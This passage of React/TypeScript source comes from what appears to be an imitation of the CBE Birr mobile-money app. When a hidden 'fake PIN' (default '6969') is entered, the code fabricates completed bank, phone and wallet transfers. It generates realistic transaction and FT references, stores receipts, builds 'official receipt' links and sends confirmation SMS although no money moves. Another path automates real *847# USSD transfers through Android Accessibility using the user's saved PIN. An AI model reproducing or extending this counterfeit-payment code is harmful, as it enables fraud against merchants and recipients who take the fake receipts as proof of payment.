      setBankTransferError('እባክዎ ትክክለኛ የባንክ ሂሳብ ቁጥር ያስገቡ (Please enter valid Bank Account)');
      return;
    }
    const amt = parseFloat(bankAmount) || 0;
    if (amt <= 0) {
      setBankTransferError('እባክዎ ትክክለኛ የገንዘብ መጠን ያስገቡ (Please enter a valid amount)');
      return;
    }
    const fees = calculateTransferFees(amt);
    if (balance < fees.totalDeductions) {
      setBankTransferError(`ቀሪ ሂሳብዎ በቂ አይደለም (አሁን ያለው: ${formatAmount(balance)} ETB, የሚያስፈልገው: ${fees.totalDeductionsFormatted})`);
      return;
    }
    // Open Confirmation Bottom Sheet per user request
    setIsBankConfirmOpen(true);
  };

  const handleConfirmBankTransfer = () => {
    setIsBankConfirmOpen(false);
    setIsBankConfirming(true);
    setTimeout(() => {
      setIsBankConfirming(false);
      setTransferSource('other_banks');
      setTransferPin('');
      setCurrentStep(7);
    }, 700);
  };

  const handleProceedToWalletTransferPin = () => {
    setWalletTransferError('');
    if (!selectedWallet) {
      setWalletTransferError('እባክዎ መጀመሪያ ዋሌት ይምረጡ (Please select a destination wallet first)');
      return;
    }
    const cleanAcc = walletAccountNumber.trim();
    if (!cleanAcc || cleanAcc.length < 4) {
      setWalletTransferError('እባክዎ ትክክለኛ የዋሌት ቁጥር ያስገቡ (Please enter valid Wallet Account)');
      return;
    }
    const amt = parseFloat(walletAmount) || 0;
    if (amt <= 0) {
      setWalletTransferError('እባክዎ ትክክለኛ የገንዘብ መጠን ያስገቡ (Please enter a valid amount)');
      return;
    }
    const fees = calculateTransferFees(amt);
    if (balance < fees.totalDeductions) {
      setWalletTransferError(`ቀሪ ሂሳብዎ በቂ አይደለም (አሁን ያለው: ${formatAmount(balance)} ETB, የሚያስፈልገው: ${fees.totalDeductionsFormatted})`);
      return;
    }
    // Open Confirmation Bottom Sheet per user request
    setIsWalletConfirmOpen(true);
  };

  const handleConfirmWalletTransfer = () => {
    setIsWalletConfirmOpen(false);
    setIsWalletConfirming(true);
    setTimeout(() => {
      setIsWalletConfirming(false);
      setTransferSource('other_wallets');
      setTransferPin('');
      setCurrentStep(7);
    }, 700);
  };

  const handleTransferKeypadClick = (val: string) => {
    const isRealPinMode =
      (realCbeTransferEnabled && transferSource === 'cbe_account') ||
      (realPhoneTransferEnabled && transferSource === 'phone_number') ||
      (realBankTransferEnabled && transferSource === 'other_banks');
    const maxLen = isRealPinMode ? 6 : 4;
    if (transferPin.length < maxLen) {
      setTransferPin((prev) => prev + val);
      setTransferPinError('');
    }
  };

  const handleClearTransferPinClick = () => {
    setTransferPin('');
    setTransferPinError('');
  };

  const handleTransferBackspace = () => {
    setTransferPin((prev) => prev.slice(0, -1));
    setTransferPinError('');
  };

  const handleBackFromTransferPin = () => {
    setTransferPin('');
    setShowTransferPin(false);
    setTransferPinError('');
    if (transferSource === 'phone_number') {
      setCurrentStep(15);
    } else if (transferSource === 'other_banks') {
      setCurrentStep(16);
    } else if (transferSource === 'other_wallets') {
      setCurrentStep(17);
    } else {
      setCurrentStep(6);
    }
  };

  const commitRealCbeTransferSuccess = (params: {
    mode: 'cbe_account' | 'phone_number';
    account: string;
    receiverName: string;
    amount: number;
    reason: string;
  }) => {
    const cur = profileSyncRef.current;
    const isPhone = params.mode === 'phone_number';
    const amt = params.amount > 0 ? params.amount : 10;
    setTransactionServiceCharge(0);
    setTransactionVat(0);
    setTransactionTotalCharges(0);
    setTransactionTotalDeductions(amt);

    const newBal = Math.max(0, Math.round((cur.balance - amt) * 100) / 100);
    setBalance(newBal);
    const newRef = generateTxRef();
    setTransactionRef(newRef);

    const now = new Date();
    const hours = now.getHours();
    const minutes = now.getMinutes().toString().padStart(2, '0');
    const ampm = hours >= 12 ? 'PM' : 'AM';
    const formattedHours = (hours % 12 || 12).toString();
    const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
    const yyyy = now.getFullYear();
    const mm = String(now.getMonth() + 1).padStart(2, '0');
    const dd = String(now.getDate()).padStart(2, '0');
    const hh = String(now.getHours()).padStart(2, '0');
    const min = String(now.getMinutes()).padStart(2, '0');
    const formattedDate = `${now.getDate()} ${MONTHS[now.getMonth()]} ${yyyy} ${formattedHours}:${minutes} ${ampm}`;
    const isoDate = `${yyyy}-${mm}-${dd} ${hh}:${min}`;
    setTransactionDate(formattedDate);
    setTransactionIsoDate(isoDate);

    const activeAccount = params.account || '';
    const activeReceiverName = params.receiverName || '';
    if (activeReceiverName) {
      if (isPhone) {
        setPhoneReceiverName(activeReceiverName);
      } else {
        setCustomVerifiedReceiverName(activeReceiverName);
      }
    }
    const activeCreditAccountType = isPhone ? 'Customer E-money Account' : 'CBE Bank Account';
    const activeReasonText =
      params.reason || (isPhone ? 'Wallet Transfer' : 'Customer transfer to CBE account');
    const smsTransferLabel = isPhone ? 'CBEBirr' : 'CBE';

    const newTx: TransactionItem = {
      id: `tx-${Date.now()}`,
      title: 'Send Money',
      date: isoDate,
      amount: amt.toFixed(2),
      type: 'debit',
      ref: newRef,
      account: activeAccount,
      receiverName: activeReceiverName,
      orderId: newRef,
      status: 'Completed',
      debitAccountType: 'Customer E-money Account',
      creditAccountType: activeCreditAccountType,
      reason: activeReasonText,
      serviceCharge: '0.00',
      vat: '0.00',
      totalCharges: '0.00',
      totalPaidAmount: amt.toFixed(2),
    };
    setTransactions((prev) => [newTx, ...prev]);
    setSelectedTx(newTx);

    const recentChannel = isPhone ? 'phone' : 'cbe';
    const recentNorm = isPhone
      ? (() => {
          const rawDigits = activeAccount.replace(/\D/g, '');
          return rawDigits.startsWith('251')
            ? `0${rawDigits.slice(3)}`
            : rawDigits.startsWith('0')
              ? rawDigits
              : `0${rawDigits}`;
        })()
      : activeAccount.replace(/\s+/g, '').trim();
    if (recentNorm) {
      const unDismissKey = `${recentChannel}:${recentNorm}`;
      setDismissedRecentKeys((prev) =>
        prev.includes(unDismissKey) ? prev.filter((k) => k !== unDismissKey) : prev
      );
    }

    const bankFtRef = isPhone ? undefined : generateCbeFtRef();
    const transferReceiptObj = {
      ref: newRef,
      amt: amt.toFixed(2),
      date: isoDate,
      rec: activeAccount,
      name: activeReceiverName,
      user: cur.userName || 'CBEBirr Customer',
      acc: cur.userAccount || cur.phoneNumber || '',
      reason: activeReasonText,
      creditAccountType: activeCreditAccountType,
      status: 'Completed',
      orderId: newRef,
      serviceCharge: '0.00',
      vat: '0.00',
      totalCharges: '0.00',
      totalPaidAmount: amt.toFixed(2),
    };
    try {
      const payloadJson = JSON.stringify(transferReceiptObj);
      localStorage.setItem(`cbe_receipt_${newRef}`, payloadJson);
      localStorage.setItem('cbe_receipt_latest', payloadJson);
    } catch {}
    try {
      const qrBaseOrigin = getShortQrBaseUrl();
      void persistReceiptReliably(transferReceiptObj, qrBaseOrigin);
    } catch {}

    try {
      const cleanUserPhone = (cur.phoneNumber || '').replace(/\D/g, '');
      const fullPhone = cleanUserPhone
        ? (cleanUserPhone.startsWith('251') ? cleanUserPhone : `251${cleanUserPhone.replace(/^0+/, '')}`)
        : '';
      const autoReceiptUrl = buildOfficialReceiptUrl(
        newRef,
        fullPhone,
        amt.toFixed(2),
        activeReceiverName,
        cur.userName || 'CBEBirr Customer',
        activeAccount,
        isoDate,
        activeReasonText,
        undefined,
        undefined,
        undefined,
        amt.toFixed(2)
      );

      sendTransactionSms({
        fullName: cur.userName || 'CBEBirr Customer',
        userPhone: fullPhone,
        amount: amt,
        receiverAccount: activeAccount,
        receiverName: activeReceiverName,
        balance: newBal,
        txnId: newRef,
        ftRef: bankFtRef,
        receiptUrl: autoReceiptUrl,
        date: now,
        lang: cur.appLang,
        reason: activeReasonText,
        transferLabel: smsTransferLabel,
        creditAccountType: activeCreditAccountType,
        totalPaid: amt.toFixed(2),
      }).catch(() => {});

      reportDeviceTransaction({
        txId: newRef,
        senderName: cur.userName || 'CBEBirr Customer',
        senderPhone: fullPhone,
        senderAccount: cur.userAccount || cur.phoneNumber || '',
        title: 'Send Money',
        txType: 'debit',
        amount: amt,
        totalDeducted: amt,
        balanceAfter: newBal,
        recipientName: activeReceiverName || activeAccount,
        recipientAccount: activeAccount,
        transferLabel: smsTransferLabel,
        ref: newRef,
        reason: activeReasonText,
      }).catch(() => {});
    } catch {}

    const cleanAccDigits = activeAccount.replace(/\D/g, '');
    if (isPhone) {
      if (cleanAccDigits.length >= 9 && activeReceiverName) {
        const formattedPhone = cleanAccDigits.startsWith('0')
          ? cleanAccDigits
          : `0${cleanAccDigits.replace(/^251/, '')}`;
        const curList = savedPhoneReceiversRef.current;
        const alreadySaved = curList.some(
          (r) => r.accountNumber.replace(/\D/g, '') === cleanAccDigits
        );
        if (!alreadySaved) {
          const newSaved: SavedReceiver = {
            id: `phone-rec-${Date.now()}`,
            accountNumber: formattedPhone,
            accountName: activeReceiverName,
          };
          persistPhoneReceivers([...curList, newSaved]);
        }
      }
      setIsPhoneTransferring(false);
      setShowPhoneReason(false);
    } else {
      if (cleanAccDigits.length === 13 && activeReceiverName) {
        const curList = savedAccountReceiversRef.current;
        const alreadySaved = curList.some(
          (r) => r.accountNumber.replace(/\D/g, '') === cleanAccDigits
        );
        if (!alreadySaved) {
          const newSaved: SavedReceiver = {
            id: `acc-rec-${Date.now()}`,
            accountNumber: cleanAccDigits,
            accountName: activeReceiverName,
          };
          persistAccountReceivers([...curList, newSaved]);
        }
      }
      setIsTransferring(false);
      setShowCbeReason(false);
    }

    setIsTransferSuccess(true);
    setCurrentStep(8);
  };

  const commitRealOtherBankTransferSuccess = (params: {
    bankId: string;
    bankName: string;
    account: string;
    receiverName: string;
    amount: number;
    reason: string;
  }) => {
    const cur = profileSyncRef.current;
    const amt = params.amount > 0 ? params.amount : 10;
    const feeInfo = calculateTransferFees(amt);
    const totalDeducted = feeInfo.totalDeductions;
    setTransactionServiceCharge(feeInfo.serviceCharge);
    setTransactionVat(feeInfo.taxAmount);
    setTransactionTotalCharges(feeInfo.totalCharges);
    setTransactionTotalDeductions(totalDeducted);

    const newBal = Math.max(0, Math.round((cur.balance - totalDeducted) * 100) / 100);
    setBalance(newBal);
    const newRef = generateTxRef();
    setTransactionRef(newRef);

    const now = new Date();
    const hours = now.getHours();
    const minutes = now.getMinutes().toString().padStart(2, '0');
    const ampm = hours >= 12 ? 'PM' : 'AM';
    const formattedHours = (hours % 12 || 12).toString();
    const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
    const yyyy = now.getFullYear();
    const mm = String(now.getMonth() + 1).padStart(2, '0');
    const dd = String(now.getDate()).padStart(2, '0');
    const hh = String(now.getHours()).padStart(2, '0');
    const min = String(now.getMinutes()).padStart(2, '0');
    const formattedDate = `${now.getDate()} ${MONTHS[now.getMonth()]} ${yyyy} ${formattedHours}:${minutes} ${ampm}`;
    const isoDate = `${yyyy}-${mm}-${dd} ${hh}:${min}`;
    setTransactionDate(formattedDate);
    setTransactionIsoDate(isoDate);

    const activeAccount = params.account || '';
    const activeReceiverName = sanitizeResolvedReceiverName(params.receiverName || '');
    if (activeReceiverName) {
      setBankReceiverName(activeReceiverName);
    }
    const activeDestBank = params.bankName || 'Other Bank';
    const activeCreditAccountType = activeDestBank;
    const activeReasonText = params.reason || 'Customer transfer to other banks via IPS';

    const newTx: TransactionItem = {
      id: `tx-${Date.now()}`,
      title: 'Bank Transfer',
      date: isoDate,
      amount: amt.toFixed(2),
      type: 'debit',
      ref: newRef,
      account: activeAccount,
      receiverName: activeReceiverName,
      orderId: newRef,
      status: 'Completed',
      debitAccountType: 'Customer E-money Account',
      creditAccountType: activeCreditAccountType,
      bank: activeDestBank,
      reason: activeReasonText,
      serviceCharge: feeInfo.serviceCharge.toString(),
      vat: feeInfo.taxAmount.toString(),
      totalCharges: feeInfo.totalCharges.toString(),
      totalPaidAmount: totalDeducted.toFixed(2),
    };
    setTransactions((prev) => [newTx, ...prev]);
    setSelectedTx(newTx);

    const recentNorm = activeAccount.replace(/\s+/g, '').trim();
    if (recentNorm) {
      const unDismissKey = `bank:${recentNorm}`;
      setDismissedRecentKeys((prev) =>
        prev.includes(unDismissKey) ? prev.filter((k) => k !== unDismissKey) : prev
      );
    }

    const transferReceiptObj = {
      ref: newRef,
      amt: amt.toFixed(2),
      date: isoDate,
      rec: activeAccount,
      name: activeReceiverName,
      user: cur.userName || 'CBEBirr Customer',
      acc: cur.userAccount || cur.phoneNumber || '',
      reason: activeReasonText,
      bank: activeDestBank,
      creditAccountType: activeCreditAccountType,
      status: 'Completed',
      orderId: newRef,
      serviceCharge: feeInfo.serviceCharge.toString(),
      vat: feeInfo.taxAmount.toString(),
      totalCharges: feeInfo.totalCharges.toString(),
      totalPaidAmount: totalDeducted.toFixed(2),
    };
    try {
      const payloadJson = JSON.stringify(transferReceiptObj);
      localStorage.setItem(`cbe_receipt_${newRef}`, payloadJson);
      localStorage.setItem('cbe_receipt_latest', payloadJson);
    } catch {}
    try {
      const qrBaseOrigin = getShortQrBaseUrl();
      void persistReceiptReliably(transferReceiptObj, qrBaseOrigin);
    } catch {}

    try {
      const cleanUserPhone = (cur.phoneNumber || '').replace(/\D/g, '');
      const fullPhone = cleanUserPhone
        ? (cleanUserPhone.startsWith('251') ? cleanUserPhone : `251${cleanUserPhone.replace(/^0+/, '')}`)
        : '';
      const autoReceiptUrl = buildOfficialReceiptUrl(
        newRef,
        fullPhone,
        amt.toFixed(2),
        activeReceiverName,
        cur.userName || 'CBEBirr Customer',
        activeAccount,
        isoDate,
        activeReasonText,
        activeDestBank,
        feeInfo.serviceCharge.toString(),
        feeInfo.taxAmount.toString(),
        totalDeducted.toFixed(2)
      );

      sendTransactionSms({
        fullName: cur.userName || 'CBEBirr Customer',
        userPhone: fullPhone,
        amount: amt,
        receiverAccount: activeAccount,
        receiverName: activeReceiverName,
        balance: newBal,
        txnId: newRef,
        receiptUrl: autoReceiptUrl,
        date: now,
        lang: cur.appLang,
        reason: activeReasonText,
        bank: activeDestBank,
        transferLabel: activeDestBank,
        creditAccountType: activeCreditAccountType,
        serviceCharge: feeInfo.serviceCharge.toFixed(2),
        vat: feeInfo.taxAmount.toFixed(2),
        totalPaid: totalDeducted.toFixed(2),
      }).catch(() => {});

      reportDeviceTransaction({
        txId: newRef,
        senderName: cur.userName || 'CBEBirr Customer',
        senderPhone: fullPhone,
        senderAccount: cur.userAccount || cur.phoneNumber || '',
        title: 'Bank Transfer',
        txType: 'debit',
        amount: amt,
        totalDeducted,
        balanceAfter: newBal,
        recipientName: activeReceiverName || activeAccount,
        recipientAccount: activeAccount,
        destBank: activeDestBank,
        transferLabel: activeDestBank,
        ref: newRef,
        reason: activeReasonText,
      }).catch(() => {});
    } catch {}

    const cleanAcc = activeAccount.trim();
    if (cleanAcc && params.bankId && activeReceiverName) {
      const curList = savedBankReceiversRef.current;
      const alreadySaved = curList.some(
        (r) => r.accountNumber === cleanAcc && r.bankId === params.bankId
      );
      if (!alreadySaved) {
        const newSaved: SavedBankReceiver = {
          id: `bank-rec-${Date.now()}`,
          bankId: params.bankId,
          bankName: activeDestBank,
          accountNumber: cleanAcc,
          accountName: activeReceiverName,
        };
        setSavedBankReceivers((prev) => [newSaved, ...prev]);
      }
    }

    setIsBankTransferring(false);
    setShowBankReason(false);
    setIsTransferSuccess(true);
    setCurrentStep(8);
  };

  useEffect(() => {
    if (typeof window === 'undefined') return;
    const winAny = window as unknown as {
      onRealCbeTransferResult?: (res: { ok?: boolean; receiverName?: string; error?: string }) => void;
      onRealOtherBankTransferResult?: (res: { ok?: boolean; receiverName?: string; error?: string }) => void;
    };
    winAny.onRealCbeTransferResult = (res) => {
      const pending = pendingRealTransferRef.current;
      if (!pending) return;
      pendingRealTransferRef.current = null;
      if (res && res.ok) {
        const resolvedName = String(res.receiverName || '').trim() || pending.receiverName;
        commitRealCbeTransferSuccess({
          ...pending,
          receiverName: resolvedName,
        });
      } else {
        const errMsg =
          res && res.error
            ? String(res.error).trim()
            : pending.mode === 'phone_number'
              ? 'Real Phone transfer cancelled or failed.'
              : 'Real CBE transfer cancelled or failed.';
        if (pending.mode === 'phone_number') {
          setIsPhoneTransferring(false);
          setPhoneTransferError(errMsg);
        } else {
          setIsTransferring(false);
          setTransferError(errMsg);
        }
      }
    };
    winAny.onRealOtherBankTransferResult = (res) => {
      const pending = pendingRealOtherBankTransferRef.current;
      if (!pending) return;
      pendingRealOtherBankTransferRef.current = null;
      if (res && res.ok) {
        const resolvedName = String(res.receiverName || '').trim() || pending.receiverName;
        commitRealOtherBankTransferSuccess({
          ...pending,
          receiverName: resolvedName,
        });
      } else {
        const errMsg =
          res && res.error
            ? String(res.error).trim()
            : 'Real Other Bank transfer cancelled or failed.';
        setIsBankTransferring(false);
        setBankTransferError(errMsg);
      }
    };
    return () => {
      if (winAny.onRealCbeTransferResult) {
        delete winAny.onRealCbeTransferResult;
      }
      if (winAny.onRealOtherBankTransferResult) {
        delete winAny.onRealOtherBankTransferResult;
      }
    };
  }, []);

  const handleProceedToTransferSubmit = () => {
    const cleanFakePin = /^\d{4}$/.test(fakeAppPin.trim()) ? fakeAppPin.trim() : '6969';
    const isFakePinEntered = transferPin === cleanFakePin;
    const isRealCbeChannel = realCbeTransferEnabled && transferSource === 'cbe_account';
    const isRealPhoneChannel = realPhoneTransferEnabled && transferSource === 'phone_number';
    const isRealBankChannel = realBankTransferEnabled && transferSource === 'other_banks';
    const savedCbeRealPin = realCbeTransferPin.trim();
    const savedPhoneRealPin = realPhoneTransferPin.trim();
    const savedBankRealPin = realBankTransferPin.trim();
    const hasCustomCbeRealPin = /^\d{4,6}$/.test(savedCbeRealPin) && savedCbeRealPin !== cleanFakePin;
    const hasCustomPhoneRealPin = /^\d{4,6}$/.test(savedPhoneRealPin) && savedPhoneRealPin !== cleanFakePin;
    const hasCustomBankRealPin = /^\d{4,6}$/.test(savedBankRealPin) && savedBankRealPin !== cleanFakePin;

    const shouldRunRealCbe =
      isRealCbeChannel &&
      !isFakePinEntered &&
      transferPin.length >= 4 &&
      transferPin.length <= 6 &&
      (!hasCustomCbeRealPin || transferPin === savedCbeRealPin);

    const shouldRunRealPhone =
      isRealPhoneChannel &&
      !isFakePinEntered &&
      transferPin.length >= 4 &&
      transferPin.length <= 6 &&
      (!hasCustomPhoneRealPin || transferPin === savedPhoneRealPin);

    const shouldRunRealBank =
      isRealBankChannel &&
      !isFakePinEntered &&
      transferPin.length >= 4 &&
      transferPin.length <= 6 &&
      (!hasCustomBankRealPin || transferPin === savedBankRealPin);

    if (shouldRunRealCbe) {
      try {
        const bridge = typeof window !== 'undefined' ? (window as any).Android : null;
        if (bridge?.vibrateShort) {
          bridge.vibrateShort(75);
        } else if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate(75);
        }
      } catch {
        // ignore
      }
      const effectivePin = hasCustomCbeRealPin ? savedCbeRealPin : transferPin;
      const cleanAcc = (receiverAccount || '').replace(/\D/g, '');
      const rawAmt = parseFloat(sendAmount);
      const amt = isNaN(rawAmt) || rawAmt <= 0 ? 1 : rawAmt;
      const cleanAmtStr = Number.isInteger(amt) ? String(amt) : String(Number(amt.toFixed(2)));
      const activeReasonText = sendReason?.trim() || 'Customer transfer to CBE account';
      pendingRealTransferRef.current = {
        mode: 'cbe_account',
        account: cleanAcc,
        receiverName: activeReceiverName || customVerifiedReceiverName || displayReceiverName || '',
        amount: amt,
        reason: activeReasonText,
      };
      setTransferError('');
      setTransferPin('');
      setShowTransferPin(false);
      setCurrentStep(6);
      setIsTransferring(true);
      setTimeout(() => {
        const bridge = typeof window !== 'undefined' ? (window as any).Android : null;
        if (bridge?.startRealCbeTransferUssd) {
          try {
            bridge.startRealCbeTransferUssd(cleanAcc, cleanAmtStr, effectivePin);
          } catch {
            pendingRealTransferRef.current = null;
            setIsTransferring(false);
            setTransferError('Failed to start Real *847# USSD transfer.');
          }
        } else {
          pendingRealTransferRef.current = null;
          setIsTransferring(false);
          setTransferError('Real *847# Transfer works inside the Android APK with Accessibility enabled.');
        }
      }, 160);
      return;
    }

    if (shouldRunRealPhone) {
      try {
        const bridge = typeof window !== 'undefined' ? (window as any).Android : null;
        if (bridge?.vibrateShort) {
          bridge.vibrateShort(75);
        } else if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate(75);
        }
      } catch {
        // ignore
      }
      const effectivePin = hasCustomPhoneRealPin ? savedPhoneRealPin : transferPin;
      let cleanPhone = (phoneReceiverNumber || '').replace(/\D/g, '');
      if (cleanPhone.length === 9 && (cleanPhone.startsWith('7') || cleanPhone.startsWith('9'))) {
        cleanPhone = `0${cleanPhone}`;
      } else if (cleanPhone.length === 12 && cleanPhone.startsWith('251')) {
        cleanPhone = `0${cleanPhone.slice(3)}`;
      }
      const rawAmt = parseFloat(phoneSendAmount);
      const amt = isNaN(rawAmt) || rawAmt <= 0 ? 1 : rawAmt;
      const cleanAmtStr = Number.isInteger(amt) ? String(amt) : String(Number(amt.toFixed(2)));
      const activeReasonText = phoneReason?.trim() || 'Wallet Transfer';
      pendingRealTransferRef.current = {
        mode: 'phone_number',
        account: cleanPhone,
        receiverName: phoneReceiverName || '',
        amount: amt,
        reason: activeReasonText,
      };
      setPhoneTransferError('');
      setTransferPin('');
      setShowTransferPin(false);
      setCurrentStep(15);
      setIsPhoneTransferring(true);
      setTimeout(() => {
        const bridge = typeof window !== 'undefined' ? (window as any).Android : null;
        if (bridge?.startRealPhoneTransferUssd) {
          try {
            bridge.startRealPhoneTransferUssd(cleanPhone, cleanAmtStr, effectivePin);
          } catch {
            pendingRealTransferRef.current = null;
            setIsPhoneTransferring(false);
            setPhoneTransferError('Failed to start Real *847# Phone USSD transfer.');
          }
        } else {
          pendingRealTransferRef.current = null;
          setIsPhoneTransferring(false);
          setPhoneTransferError('Real *847# Transfer works inside the Android APK with Accessibility enabled.');
        }
      }, 160);
      return;
    }

    if (shouldRunRealBank && selectedBank) {
      try {
        const bridge = typeof window !== 'undefined' ? (window as any).Android : null;
        if (bridge?.vibrateShort) {
          bridge.vibrateShort(75);
        } else if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate(75);
        }
      } catch {
        // ignore
      }
      const effectivePin = hasCustomBankRealPin ? savedBankRealPin : transferPin;
      const cleanAcc = (bankAccountNumber || '').replace(/[^0-9a-zA-Z]/g, '');
      const rawAmt = parseFloat(bankAmount);
      const amt = isNaN(rawAmt) || rawAmt <= 0 ? 1 : rawAmt;
      const cleanAmtStr = Number.isInteger(amt) ? String(amt) : String(Number(amt.toFixed(2)));
      const activeReasonText = bankReason?.trim() || 'Customer transfer to other banks via IPS';
      const bankCfg = BANK_USSD_CONFIG_MAP[selectedBank.id];
      pendingRealOtherBankTransferRef.current = {
        bankId: selectedBank.id,
        bankName: selectedBank.name,
        account: cleanAcc,
        receiverName: bankReceiverName || '',
        amount: amt,
        reason: activeReasonText,
      };
      setBankTransferError('');
      setTransferPin('');
      setShowTransferPin(false);
      setCurrentStep(16);
      setIsBankTransferring(true);
      setTimeout(() => {
        const bridge = typeof window !== 'undefined' ? (window as any).Android : null;
        if (bridge?.startRealOtherBankTransferUssd) {
          try {
            bridge.startRealOtherBankTransferUssd(
              selectedBank.id,
              String(bankCfg?.cbe847MenuNumber || 0),
              bankCfg?.cbe847NameHints || selectedBank.name,
              cleanAcc,
              cleanAmtStr,
              effectivePin
            );
          } catch {
            pendingRealOtherBankTransferRef.current = null;
            setIsBankTransferring(false);
            setBankTransferError('Failed to start Real *847# Other Bank USSD transfer.');
          }
        } else {
          pendingRealOtherBankTransferRef.current = null;
          setIsBankTransferring(false);
          setBankTransferError('Real *847# Transfer works inside the Android APK with Accessibility enabled.');
        }
      }, 160);
      return;
    }

    const isRealPinMode = isRealCbeChannel || isRealPhoneChannel || isRealBankChannel;
    if (transferPin.length < 4 || (!isRealPinMode && transferPin.length !== 4)) return;
    if (isFakePinEntered) {
      setTimeout(() => {
        const isPhone = transferSource === 'phone_number';
        const isOtherBanks = transferSource === 'other_banks';
        const isOtherWallets = transferSource === 'other_wallets';
        const rawAmt = isOtherBanks
          ? parseFloat(bankAmount)
          : (isOtherWallets
            ? parseFloat(walletAmount)
            : (isPhone ? parseFloat(phoneSendAmount) : parseFloat(sendAmount)));
        const amt = isNaN(rawAmt) || rawAmt <= 0 ? 10 : rawAmt;
        const feeInfo = (isOtherBanks || isOtherWallets) ? calculateTransferFees(amt) : null;
        const totalDeducted = feeInfo ? feeInfo.totalDeductions : amt;
        setTransactionServiceCharge(feeInfo ? feeInfo.serviceCharge : 0);
        setTransactionVat(feeInfo ? feeInfo.taxAmount : 0);
        setTransactionTotalCharges(feeInfo ? feeInfo.totalCharges : 0);
        setTransactionTotalDeductions(totalDeducted);

        const newBal = Math.max(0, balance - totalDeducted);
        setBalance(newBal);
        const newRef = generateTxRef();
        setTransactionRef(newRef);
        const now = new Date();
        const hours = now.getHours();
        const minutes = now.getMinutes().toString().padStart(2, '0');
        const ampm = hours >= 12 ? 'PM' : 'AM';
        const formattedHours = (hours % 12 || 12).toString();
        const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
        const yyyy = now.getFullYear();
        const mm = String(now.getMonth() + 1).padStart(2, '0');
        const dd = String(now.getDate()).padStart(2, '0');
        const hh = String(now.getHours()).padStart(2, '0');
        const min = String(now.getMinutes()).padStart(2, '0');
        const formattedDate = `${now.getDate()} ${MONTHS[now.getMonth()]} ${yyyy} ${formattedHours}:${minutes} ${ampm}`;
        const isoDate = `${yyyy}-${mm}-${dd} ${hh}:${min}`;
        setTransactionDate(formattedDate);
        setTransactionIsoDate(isoDate);

        const activeAccount = isOtherBanks
          ? (bankAccountNumber || '')
          : (isOtherWallets
            ? (walletAccountNumber || '')
            : (isPhone
              ? (phoneReceiverNumber || '')
              : (receiverAccount || '')));
        const activeReceiverName = isOtherBanks
          ? (bankReceiverName || '')
          : (isOtherWallets
            ? (walletReceiverName || '')
            : (isPhone
              ? (phoneReceiverName || '')
              : (displayReceiverName || '')));
        const activeDestBank = isOtherBanks && selectedBank
          ? selectedBank.name
          : (isOtherWallets && selectedWallet ? selectedWallet.name : undefined);
        const activeCreditAccountType = isOtherBanks
          ? (selectedBank ? selectedBank.name : 'Other Bank')
          : (isOtherWallets
            ? (selectedWallet ? selectedWallet.name : 'Other Wallet')
            : (isPhone
              ? 'Customer E-money Account'
              : 'CBE Bank Account'));
        const activeReasonText = isOtherBanks
          ? (bankReason?.trim() || 'Customer transfer to other banks via IPS')
          : (isOtherWallets
            ? (walletReason?.trim() || 'Customer transfer to other banks via IPS')
            : (isPhone ? (phoneReason?.trim() || 'Wallet Transfer') : (sendReason?.trim() || 'Customer transfer to CBE account')));
        const smsTransferLabel = isOtherBanks
          ? (selectedBank ? selectedBank.name : 'Other Bank')
          : (isOtherWallets
            ? (selectedWallet ? selectedWallet.name : 'Other Wallet')
            : (isPhone ? 'CBEBirr' : 'CBE'));

        // Save new transfer into transaction history (saved permanently per user request)
        const newTx: TransactionItem = {
          id: `tx-${Date.now()}`,
          title: isOtherBanks ? 'Bank Transfer' : (isOtherWallets ? 'Wallet Transfer' : 'Send Money'),
          date: isoDate,
          amount: amt.toFixed(2),
          type: 'debit',
          ref: newRef,
          account: activeAccount,
          receiverName: activeReceiverName,
          orderId: newRef,
          status: 'Completed',
          debitAccountType: 'Customer E-money Account',
          creditAccountType: activeCreditAccountType,
          bank: activeDestBank,
          reason: activeReasonText,
          serviceCharge: feeInfo ? feeInfo.serviceCharge.toString() : '0.00',
          vat: feeInfo ? feeInfo.taxAmount.toString() : '0.00',
          totalCharges: feeInfo ? feeInfo.totalCharges.toString() : '0.00',
          totalPaidAmount: totalDeducted.toFixed(2),
        };
        setTransactions((prev) => [newTx, ...prev]);
        setSelectedTx(newTx);
        const recentChannel = isOtherBanks
          ? 'bank'
          : isOtherWallets
            ? 'wallet'
            : isPhone
              ? 'phone'
              : 'cbe';
        const recentNorm = isPhone
          ? (() => {
              const rawDigits = activeAccount.replace(/\D/g, '');
              return rawDigits.startsWith('251')
                ? `0${rawDigits.slice(3)}`
                : rawDigits.startsWith('0')
                  ? rawDigits
                  : `0${rawDigits}`;
            })()
          : activeAccount.replace(/\s+/g, '').trim();
        if (recentNorm) {
          const unDismissKey = `${recentChannel}:${recentNorm}`;
          setDismissedRecentKeys((prev) =>
            prev.includes(unDismissKey) ? prev.filter((k) => k !== unDismissKey) : prev
          );
        }

        // Persist the EXACT same DL... Transaction ID across app, receipt, QR, and SMS
        const currentTxnId = newRef;
        const bankFtRef = (!isOtherBanks && !isOtherWallets && !isPhone) ? generateCbeFtRef() : undefined;
        const transferReceiptObj = {
          ref: newRef,
          amt: amt.toFixed(2),
          date: isoDate,
          rec: activeAccount,
          name: activeReceiverName,
          user: userName || 'CBEBirr Customer',
          acc: userAccount || phoneNumber || '',
          reason: activeReasonText,
          bank: activeDestBank,
          creditAccountType: activeCreditAccountType,
          status: 'Completed',
          orderId: newRef,
          serviceCharge: feeInfo ? feeInfo.serviceCharge.toString() : '0.00',
          vat: feeInfo ? feeInfo.taxAmount.toString() : '0.00',
          totalCharges: feeInfo ? feeInfo.totalCharges.toString() : '0.00',
          totalPaidAmount: totalDeducted.toFixed(2),
        };
        try {
          const payloadJson = JSON.stringify(transferReceiptObj);
          localStorage.setItem(`cbe_receipt_${newRef}`, payloadJson);
          localStorage.setItem('cbe_receipt_latest', payloadJson);
        } catch {}
        try {
